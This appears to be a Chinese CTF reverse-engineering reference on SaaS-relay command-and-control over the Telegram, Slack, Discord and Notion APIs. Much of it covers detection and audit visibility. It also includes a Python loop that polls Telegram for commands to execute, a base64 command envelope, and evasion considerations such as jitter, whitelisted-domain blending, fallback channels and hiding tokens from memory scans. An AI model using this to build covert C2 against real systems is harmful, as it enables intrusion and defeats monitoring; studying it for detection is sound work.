---
title: "CTF Reverse - SaaS 中继 C2"
categories: ["reverse"]
topics:
  - "SaaS 中继信道模型"
  - "Telegram Bot API 轮询"
  - "Slack 与 Discord Web API"
  - "令牌最小权限与撤销"
  - "SaaS 审计日志与出口策略"
signals:
  - "样本字符串中出现 api.telegram.org、slack.com/api、discord.com/api 等固定 SaaS 端点"
  - "进程以固定间隔发起短 HTTPS 请求，且无用户交互或业务定时器理由"
  - "配置或内存中出现 bot token 形态字符串（数字 ID 加冒号长串、xoxb- 前缀、Bot 前缀头）"
  - "主机只对少数 SaaS 域名放行出站，其余连接被代理拒绝"
  - "代理日志中同一 User-Agent 反复访问 getUpdates、conversations.history 一类只读方法"
  - "企业 Slack/Discord 审计日志出现新建 bot、incoming webhook 或异常频次消息"
load_when: "当样本、配置或流量中出现 SaaS 平台端点、bot token、固定间隔轮询，或需要判断 SaaS 中继信道在当前网络与套餐下是否仍可用、会留下哪些审计痕迹时加载本文。"
---

# CTF Reverse - SaaS 中继 C2

> **适用版本**：Windows 10 22H2 (19045) / Windows 11 23H2 (22631)·24H2 (26100) / Ubuntu 24.04 (kernel 6.8) / macOS 15；SaaS 侧以各平台 2025 年公开 API 版本为准
> **最后更新**：2026-12-14
> **覆盖**：覆盖 Telegram Bot API、Slack Web API、Discord REST、Notion API 作为低带宽 C2 信道的取件/回传模型、令牌权限与审计可见性；不覆盖植入体工程、TLS 指纹伪造与流量对抗
> **参考**：Telegram Bot API 文档、Slack API 文档、Discord Developer Docs、MITRE ATT&CK T1102
> **边界**：与 `knowledge/misc-malware-analysis.md` 分工——该文负责恶意样本的通用分析与检测基线，本文只讲 SaaS 中继这一信道的协议语义、权限模型与版本窗口

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

SaaS 中继的识别不靠单一 IoC，而靠「固定域名 + 固定节奏 + 非浏览器客户端」三件套同时出现。下面每一条都给出观察点、判断含义与可以直接敲的下一步。

1. **看到** 静态字符串里出现 `api.telegram.org`、`slack.com/api`、`discord.com/api`、`notion.so/v1` 一类固定端点 → **意味着** 信道大概率是 SaaS API 轮询而非自建 C2 → **下一步** `strings -a sample.bin | grep -Eo 'https://[a-z0-9./_-]+' | sort -u`，把端点与路径一起列出来。
2. **看到** 代理或防火墙日志按固定间隔出现同一目的域名的短连接 → **意味着** 存在 sleep/jitter 轮询循环 → **下一步** 按秒聚合连接时间戳，统计间隔的均值与标准差；标准差远小于均值说明 jitter 很弱。
3. **看到** 配置块里有 `<6 位以上数字>:<30 位以上字母数字>` 或 `xoxb-` 前缀 → **意味着** bot token 明文落盘或落在注册表值里 → **下一步** 用 `grep -Eo 'xoxb-[A-Za-z0-9-]+|[0-9]{6,}:[A-Za-z0-9_-]{30,}'` 提取，证据只保留前后各 4 字符。
4. **看到** 进程发起 TLS 但 JA4 或 User-Agent 与浏览器明显不符 → **意味着** 非浏览器客户端直连 API，常见于脚本或 Go/Rust 植入体 → **下一步** `zeek -r cap.pcap` 后 `zeek-cut ja4 sni server_name < ssl.log`，与 `curl`、`python-requests`、`Go-http-client` 的已知指纹对比。
5. **看到** Sysmon EventID 3 目的 IP 极少、EventID 22 查询集中在平台域名 → **意味着** 出口白名单生效，样本只保留一条信道 → **下一步** 导出 `EventID=22` 的 `QueryName` 频次表，确认是否有 DNS 层面的备用取址。
6. **看到** 企业 Slack 管理后台出现新建 bot、incoming webhook 或异常消息频次 → **意味着** 建信道动作已进审计日志 → **下一步** 导出 Audit Logs，按 `actor`、`action`、`entity` 过滤，时间对齐主机侧首次外联。
7. **看到** 同一 bot 的 `getUpdates` 在两端同时调用并返回 409 → **意味着** 多实例抢同一 token，或残留 webhook 未清 → **下一步** 调 `getWebhookInfo` 看 `url` 是否为空、`pending_update_count` 是否堆积。
8. **看到** HTTP 200 但业务侧毫无反应 → **意味着** Slack/Telegram 风格 `ok:false`，错误在 body 不在状态码 → **下一步** `jq '{ok,error,description}'` 读响应体，不要只看 `$?`。
9. **看到** 流量只在特定时段出现、其余时间完全静默 → **意味着** 人为操作窗口或规避非工作时段检测 → **下一步** 按小时聚合字节数与消息数，与 VPN/登录日志做时间对齐。

## 核心知识点

SaaS 中继的本质是「拿别人的高信誉基础设施当存储与传输层」：控制端与植入体都不直接互连，而是各自作为客户端去读写同一个 SaaS 对象（聊天、频道、文档块）。因此它没有监听端口、没有自建域名，代价是带宽、延迟与平台策略全部受制于人。

### 信道模型：轮询、长轮询与 Webhook

三种取件方式决定了样本的形态与检测面：

- **短轮询**：每隔 N 秒 `GET` 一次消息列表，带游标（offset / oldest / after）。实现最简单，特征是「固定间隔 + 空响应也照发」。
- **长轮询**：请求挂起直到有新消息或超时，Telegram 的 `timeout` 参数就是这种语义。它把请求频率降下来，但单连接存活时间变长，中间盒空闲超时会切断。
- **Webhook**：平台主动向植入体侧的公网地址 POST。实时性最好，但要求入站可达 + 有效 TLS 证书，等于把「无监听端口」的优势丢掉，红队场景一般不选。

游标必须持久化，否则重启后会重复执行旧指令：

```text
cursor = load_state()                  # offset / last_message_id / oldest_ts
loop:
    batch = fetch(cursor)
    for msg in batch:
        run(msg); cursor = msg.cursor  # 先执行后推进，或先推进后执行按幂等设计决定
        save_state(cursor)
    sleep(base + random.uniform(0, jitter))
```

关键参数是 `interval`、`jitter`、`timeout` 与 `limit`。`limit` 越大单次拿到的指令越多，但响应体也越大，容易在代理侧形成「下载型」流量特征。

### Telegram Bot API：偏移、冲突与文件取件

Telegram 是最常见的 SaaS 中继，原因是注册零成本、API 极简、没有企业租户概念。

- 端点形如 `https://api.telegram.org/bot<TOKEN>/<method>`，`getMe` 可用于验证 token 是否有效。
- `getUpdates` 的 `offset` 语义是「确认收到并丢弃小于该值的更新」，正确用法是 `offset = last_update_id + 1`；不推进就会反复拿到同一条。
- **409 Conflict** 的典型原因是该 bot 已设置 webhook，或同一 token 被两个进程同时长轮询。排查先 `deleteWebhook`，再确认只有一个消费者。
- 单条消息文本上限 4096 字符，超长会被 API 拒绝而不是截断，分片要在应用层做。
- 触发限流时返回 429，响应体 `parameters.retry_after` 给出应等待的秒数，硬编码 sleep 不如读这个字段。
- 取文件是两步：先 `getFile` 拿 `file_path`，再请求 `https://api.telegram.org/file/bot<TOKEN>/<file_path>`；文件 URL 含 token，会进代理日志。
- 若使用 webhook，可设置 `secret_token`，平台会在 `X-Telegram-Bot-Api-Secret-Token` 头回传，用于拒绝伪造更新。

### Slack 与 Discord 的等价原语

Slack 的语义是「工作区 + 频道 + bot 用户」，天然混在业务流量里：

- 基址 `https://slack.com/api/<method>`，认证头 `Authorization: Bearer xoxb-...`；`auth.test` 可确认 token 与团队。
- 取件用 `conversations.history`（`channel`、`oldest`、`latest`、`limit`），发件用 `chat.postMessage`；读私有频道需要 `groups:history` 一类 scope。
- **所有响应都是 HTTP 200**，必须读 JSON 的 `ok` 字段；`ok:false` 时 `error` 才是真正原因（如 `not_in_channel`、`missing_scope`、`ratelimited`）。
- 速率限制按 method 分 Tier，`chat.postMessage` 约每频道每秒 1 条，`conversations.history` 属于更宽的一档；超限同样走 429 + `Retry-After`。

Discord 的语义是「频道消息 + snowflake 游标」：

- 基址 `https://discord.com/api/v10`，认证头 `Authorization: Bot <TOKEN>`；`GET /channels/{id}/messages?limit=50&after=<snowflake>` 是增量取件，`after` 单调递增、天然可做游标。
- 单条消息 2000 字符，超长直接 400；发送频率按 route 分桶，429 响应带 `retry_after`。
- 需要实时性时走 Gateway WebSocket，代价是长连接心跳与固定客户端指纹；纯轮询反而更容易混入普通 REST 流量。

Notion 的语义是「页面 + 块」，适合超低速率任务下发：读 `GET /v1/blocks/{block_id}/children`、写 `PATCH /v1/blocks/{block_id}/children`，必须带 `Notion-Version` 头，平均约 3 请求/秒。它的好处是看起来像文档同步，坏处是每次读写都留 `last_edited_by`。

### 令牌与权限最小化

bot token 就是信道的全部控制权，等价于「知道地址 + 能读能写」。工程上要守的几条：

- 一个信道一个 bot，不复用生产集成；scope 只给读消息与发消息，绝不给管理类权限。
- 频道/聊天 ID 写死并做白名单校验，收到非预期 `chat_id` 的消息直接丢弃，防止被第三方注入指令。
- token 只驻留内存，不写日志、不进异常堆栈、不拼进 URL 查询串（查询串会进代理与浏览器历史）。
- 支持撤销与轮换：Telegram 通过 BotFather 重新生成 token，Slack 在 app 配置里 rotate，Discord 在 Developer Portal 重置。撤销后旧 token 立即失效，这是收尾阶段最有效的一步。
- 入站 webhook 必须校验来源（Telegram 的 `secret_token`、Slack 的 signing secret、Discord 的 ed25519 交互签名），否则任何人都能向信道投递伪指令。

### 遥测与审计：企业版与个人版的差别

同一条信道，落在不同套餐上可见性差一个数量级：

- **Slack**：Enterprise Grid 提供 Audit Logs API，能查到 bot 安装、scope 变更、消息删除等管理动作；免费版/个人版没有这套接口，但平台侧仍有滥用检测。
- **Discord**：服务器审计日志记录管理动作（建频道、改权限、踢人），普通 bot 消息不进审计日志；企业侧通常靠出口代理与 CASB 补可见性。
- **Telegram**：没有面向租户的审计接口，取证只能靠主机侧内存、代理日志与平台配合。
- **通用可见层**：出口代理的 `Host`/`SNI`/`User-Agent`、DNS 查询、TLS `ja4`、消息体大小与节奏。CASB/SSE 产品会把「非浏览器客户端访问 SaaS API」单独打分。
- **平台侧封禁**：滥用检测会以 bot 为单位封停，表现为 `401 Unauthorized` 或 `getMe` 失败；这类封禁不区分免费版与企业版，但企业版会同时出现在审计日志里。

### 时效性：当前版本窗口与失效分层

- **版本窗口**：Telegram Bot API 在 2024–2025 持续增列方法，但 `getUpdates`/`sendMessage` 的语义与限制未变；Discord REST 稳定在 v10；Slack Web API 按 method 分 Tier 且持续收紧 scope；Notion 要求显式 `Notion-Version`，版本号随官方发布演进。
- **原语仍成立**：只要能出站 HTTPS，就能读写上述任一平台的消息对象，低带宽指令下发与回传没有根本障碍。
- **条件可用**：企业出口默认走代理白名单，只放行已批准 SaaS；TLS 检查会暴露非浏览器指纹；免费套餐没有审计但平台可随时封 bot；消息长度与速率上限使「SaaS 当文件通道」不可行。
- **已失效的做法**：把 SaaS 当高速数据通道（每次传几十 KB、秒级轮询）会立刻触发 429 与滥用检测；用已关闭免费读接口的社交平台（如 2023 年后大幅收紧的 X/Twitter API）做取件，成本与门槛都已不可接受。
- **近 24 个月变化（2024–2026）**：CASB/SSE 普及，使「只允许已知 SaaS 域名」成为企业默认策略；平台对自动化 bot 的滥用判定更积极；企业版审计日志更常被接入 SIEM，建信道动作的留痕时间从「数天」缩到「分钟级」。

## 攻击链与解题流程

以下流程用于 CTF 中复现信道或在授权评估中验证可行性，回连地址与令牌使用不可路由的示例值，不提供可直接对外的成品。

### Step 1 探测出口与 SaaS 可达性

**目的**：确认目标网络能否直连平台 API，以及是否存在 TLS 中间人。

**命令**：

```bash
for h in api.telegram.org slack.com discord.com; do
  echo "== $h"; curl -sS -o /dev/null -w '%{http_code} %{time_total}\n' --max-time 6 "https://$h/" || true
done
openssl s_client -connect api.telegram.org:443 -servername api.telegram.org </dev/null 2>/dev/null | openssl x509 -noout -issuer -dates
```

**失败分支**：连接重置或 403 时先看 PAC/代理白名单，再试平台备用域名；若证书 issuer 不是公共 CA，说明链路被 TLS 检查，改用「只读、低频、合法 UA」的最小验证，仍不通则放弃该信道。

### Step 2 建立最小权限信道

**目的**：用单 bot、单会话验证双向读写，不引入任何管理权限。

**命令**：

```bash
TOKEN='<BOT_TOKEN>'
curl -s "https://api.telegram.org/bot$TOKEN/getMe" | jq '{ok,result:{id:.result.id,username:.result.username}}'
curl -s "https://api.telegram.org/bot$TOKEN/sendMessage" -d chat_id='<CHAT_ID>' -d text='probe' | jq '{ok,error_code,description}'
```

**失败分支**：`401` 说明 token 错或已被撤销；`400 chat not found` 说明 chat_id 未与 bot 建立会话；`409` 说明 webhook 冲突，先 `deleteWebhook` 再重试。

### Step 3 实现取件循环与游标持久化

**目的**：稳定拿到增量指令，重启不重复执行。

**命令**：

```python
offset = int(open("state").read() or 0)
while True:
    r = requests.get(f"https://api.telegram.org/bot{TOKEN}/getUpdates",
                     params={"offset": offset, "timeout": 25, "limit": 10}, timeout=40)
    data = r.json()
    if not data.get("ok"):
        time.sleep(5); continue
    for u in data["result"]:
        handle(u); offset = u["update_id"] + 1
        open("state", "w").write(str(offset))
    time.sleep(random.uniform(1, 3))
```

**失败分支**：出现重复指令说明游标未落盘或写盘失败；持续 429 时读 `parameters.retry_after` 退避；一直空结果时检查 `allowed_updates` 是否把 `message` 过滤掉了。

### Step 4 指令编码、分片与回执

**目的**：让指令在长度限制内可靠传输，并能确认执行结果。

**命令**：

```text
envelope = {"id": uuid4, "ts": epoch, "cmd": base64(cmd_bytes), "n": i, "of": total}
发送：chat.postMessage(text=json.dumps(envelope))   # 单条控制在 4096 字符内
回执：sendMessage(reply_to_message_id=..., text=json.dumps({"id":..., "rc":0}))
```

**失败分支**：400 且提示长度超限时按 3 KB 一片重切；乱码时统一 UTF-8 并检查 base64 是否被 URL 编码破坏；回执丢失时依赖 `id` 做幂等，不要靠消息顺序。

### Step 5 清理与审计核验

**目的**：确认信道已断，并评估已产生的可见痕迹。

**命令**：

```bash
curl -s "https://api.telegram.org/bot$TOKEN/deleteWebhook" | jq .
# 随后在平台侧撤销 token；Slack 检查 Audit Logs，Discord 检查服务器审计日志
grep -iE 'api\.telegram\.org|slack\.com/api|discord\.com/api' /var/log/proxy/access.log | tail -50
```

**失败分支**：消息删不掉是常态（平台限制删除时限），此时唯一有效动作是撤销 token；若审计日志已进 SIEM，按「已暴露」处理，不再复用同一 bot 与同一频道。

## 常见变体与绕过

| 变体 | 适用条件 | 差异 | 代价 / 检测面 |
| --- | --- | --- | --- |
| Telegram 长轮询 `getUpdates` | 可出站 HTTPS | 实现最短，游标即 `update_id` | 端点固定、空轮询也发请求，节奏特征明显 |
| Telegram Webhook + 反代 | 有公网域名与证书 | 实时、无需轮询 | 暴露入站面，域名与证书进 CT 日志 |
| Slack bot 轮询 `conversations.history` | 目标租户已装该 app | 混入企业白名单流量 | scope 审批、Audit Logs、消息留存 |
| Slack incoming webhook 单向 | 只需回传结果 | 无需读权限，配置最简 | 无法下发指令；webhook URL 泄露即信道失守 |
| Discord REST 轮询 | 有 bot token | snowflake 分页天然单调 | 429 分桶、`Authorization: Bot` 头特征 |
| Discord Gateway WebSocket | 需要实时指令 | 长连接、事件驱动 | 心跳与客户端指纹、连接存活时间异常 |
| Notion 块读写 | 有 integration token | 看起来像文档同步 | 约 3 rps、`Notion-Version` 头、编辑者留痕 |
| 企业 IM webhook（飞书/钉钉/企业微信） | 已在租户内 | 与业务通知同域，最不显眼 | 租户管理员可见、机器人日志完整、溯源容易 |
| SaaS 附件/文件托管取件 | 有上传权限 | 单次可传较大载荷 | 文件留存与哈希可查，下载行为可审计 |

选择顺序通常是：先看目标已批准哪些 SaaS 域名（白名单决定可行性），再看是否需要双向（单向 webhook 最省事），最后才考虑实时性。

## 工具与脚本模板

| 工具 | 用途 | 关键参数 / 用法 |
| --- | --- | --- |
| `curl` | 直接验证端点、读响应头与限流字段 | `-sS -D - -o /dev/null`、`--max-time`、`-x` 指定代理 |
| `jq` | 解析 `ok`/`error`/`retry_after` | `jq '{ok,error,parameters}'` |
| `python-requests` | 写轮询与回执逻辑 | `params`、`timeout`、`Session` 复用连接 |
| `python-telegram-bot` | 验证 Bot API 行为与更新类型 | `Application.builder()`、`get_updates` 偏移语义 |
| `slack_sdk` | 调 Web API 并处理 `ok:false` | `WebClient(token=...)`、`retry_handlers` |
| `discord.py` | REST 与 Gateway 两种取件对照 | `commands.Bot`、`history(after=...)` |
| `notion-client` | 读写块结构 | `blocks.children.list`、`Notion-Version` 头 |
| `mitmproxy` | 观察客户端真实请求与 TLS 指纹 | `mitmproxy -p 8080`、`--set tls_version_client_min=TLS1_2` |
| `tshark` | 从 pcap 提取 SNI 与请求节奏 | `-Y 'tls.handshake.extensions_server_name' -T fields -e frame.time -e ...` |
| `Zeek` | 生成 `ssl.log`/`dns.log`/`http.log` 供关联 | `zeek -r cap.pcap`，再用 `zeek-cut` 取字段 |
| `RITA` | 对周期性外联做 beacon 打分 | 导入 Zeek 日志后看 score 与间隔分布 |
| Sysmon | 主机侧网络与 DNS 证据 | EventID 3（网络连接）、22（DNS 查询） |

下面的脚本只做「出网面体检」：解析 DNS、看 TLS 证书签发者、记录状态码与限流头，不携带任何令牌、不发送业务数据。

```python
#!/usr/bin/env python3
# 用途：SaaS 中继信道出网面体检（只发无害 GET，不含令牌）
import socket
import ssl
import urllib.request
from urllib.parse import urlsplit

TARGETS = [
    ("telegram", "https://api.telegram.org/"),
    ("slack", "https://slack.com/api/api.test"),
    ("discord", "https://discord.com/api/v10/gateway"),
    ("notion", "https://api.notion.com/v1/"),
]


def tls_issuer(host: str, timeout: float = 5.0):
    """取对端证书的 issuer 与到期时间，用于判断是否被 TLS 中间人替换"""
    ctx = ssl.create_default_context()
    with socket.create_connection((host, 443), timeout=timeout) as raw:
        with ctx.wrap_socket(raw, server_hostname=host) as s:
            cert = s.getpeercert()
            return cert.get("issuer"), cert.get("notAfter")


def probe(name: str, url: str):
    host = urlsplit(url).hostname
    try:
        addrs = sorted({ai[4][0] for ai in socket.getaddrinfo(host, 443)})
        req = urllib.request.Request(url, headers={"User-Agent": "probe/1.0"})
        with urllib.request.urlopen(req, timeout=6) as resp:
            # 平台限流字段位置不同，逐个打印，缺失即为 None
            print(f"[{name}] HTTP {resp.status} ip={addrs[:3]}")
            print(f"  server={resp.headers.get('Server')} "
                  f"retry_after={resp.headers.get('Retry-After')} "
                  f"ratelimit={resp.headers.get('X-RateLimit-Limit')}")
    except Exception as exc:  # 代理拦截、证书错误、超时都走这里
        print(f"[{name}] FAIL {type(exc).__name__}: {exc}")
        return
    issuer, not_after = tls_issuer(host)
    print(f"  issuer={issuer} not_after={not_after}")


if __name__ == "__main__":
    for name, url in TARGETS:
        probe(name, url)
```

判读要点：`issuer` 出现企业 CA 名称说明链路上有 TLS 检查；`FAIL` 集中在同一类异常说明是出口策略而非平台故障；四个目标只有部分可达，说明白名单是逐个域名配置的。

## 易错点与验证

| 现象 | 根因 | 验证方法 |
| --- | --- | --- |
| `getUpdates` 持续 409 | 该 bot 已设置 webhook，或同一 token 被两个消费者长轮询 | `getWebhookInfo` 看 `url` 是否为空；停掉多余实例后重试 |
| Slack 接口 HTTP 200 但功能不生效 | 错误在 JSON 的 `ok:false`，不在状态码 | `jq '{ok,error}'`，按 `error` 查 scope 或频道成员关系 |
| 轮询很稳但指令延迟到分钟级 | `timeout` 与 `limit` 配置不当，或中间盒切断长连接 | 对比请求发出与响应返回时间，检查代理空闲超时设置 |
| 消息发出后对方收到多条 | 游标未持久化，重启后从旧 offset 重放 | 在日志里打 `update_id`/`message_id`，看是否重复 |
| 大段 base64 发送失败 | 超过单条消息上限（Telegram 4096 / Discord 2000） | 发送前 `len(text)` 校验，按 3 KB 分片并带序号 |
| 令牌在流量里以明文出现 | token 被拼进 URL 查询串，或落进异常堆栈 | 抓包搜 `bot`/`token=`；检查崩溃日志与代理访问日志 |
| 企业侧完全看不到任何记录 | 客户端走了 DoH 或直连 IP，绕过代理日志 | 在 DNS 出口与防火墙两侧同时取证，确认是否有旁路 |
| 撤销 token 后仍有流量 | 样本内置了备用 token 或备用平台 | 全量提取字符串中的候选凭证，逐个 `getMe` 验证 |

## 进阶方向

1. **平台滥用检测的触发阈值**：不同平台对「新 bot + 固定间隔 + 小消息」的判定阈值没有公开文档，需要用测试租户做分级实验，标「未验证」。
2. **Slack Socket Mode 的无入站长连接**：app-level token 换 WebSocket，能绕开 webhook 的入站要求，但与 Gateway 一样留下长连接特征，实际可行性需在目标网络复测。
3. **CASB 对 SaaS API 的可见性边界**：只放行域名的策略能否看穿 `getUpdates` 语义，取决于是否做 TLS 解密与 API 解析，需按具体产品验证。
4. **token 在内存中的最小暴露面**：是否能把 token 只保留在加密堆或句柄表、避免被 `strings`/内存扫描直接命中，属于工程取舍，未验证。
5. **多平台冗余信道的切换代价**：同时挂 Telegram 与 Slack 两条信道时，任何一条被撤销都应自动降级，切换延迟与状态一致性仍需实测。

## 参考来源

- [Telegram Bot API](https://core.telegram.org/bots/api) （访问于 2026-12-14）
- [Telegram Bots FAQ](https://core.telegram.org/bots/faq) （访问于 2026-12-14）
- [Slack Web API](https://api.slack.com/web) （访问于 2026-12-14）
- [Slack Rate Limits](https://api.slack.com/docs/rate-limits) （访问于 2026-12-14）
- [Discord Developer Docs - Reference](https://discord.com/developers/docs/reference) （访问于 2026-12-14）
- [Notion API Reference](https://developers.notion.com/reference/intro) （访问于 2026-12-14）
- [MITRE ATT&CK T1102: Web Service](https://attack.mitre.org/techniques/T1102/) （访问于 2026-12-14）
- [RITA - Real Intelligence Threat Analytics](https://github.com/activecm/rita) （访问于 2026-12-14）
